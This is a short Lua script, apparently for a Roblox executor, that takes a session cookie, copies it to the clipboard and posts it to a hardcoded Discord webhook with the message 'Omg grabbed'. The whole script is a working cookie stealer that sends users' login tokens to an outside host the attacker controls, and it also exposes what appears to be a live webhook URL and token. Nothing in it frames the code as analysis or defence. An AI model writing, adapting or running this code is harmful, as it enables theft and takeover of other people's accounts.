```lua
local url = "https://discord.com/api/webhooks/1479471889113153566/hqEsk_L70Dcc3WFhKAeEHZzmAxc-M5FsfxqNxby6d3iHvgpPYjmh-L0g8rD-DwBvBpun"
repeat task.wait()until cookie
setclipboard(cookie)
print(cookie)
local req=(Xeno and Xeno.request)or(syn and syn.request)or(http_request)
local data = {
    content = "Omg grabbed " .. tostring(cookie)
}
local body = game:GetService("HttpService"):JSONEncode(data)
http_request({
    Url = url,
    Method = "POST",
    Headers = {
        ["Content-Type"] = "application/json"
    },
    Body = body
})
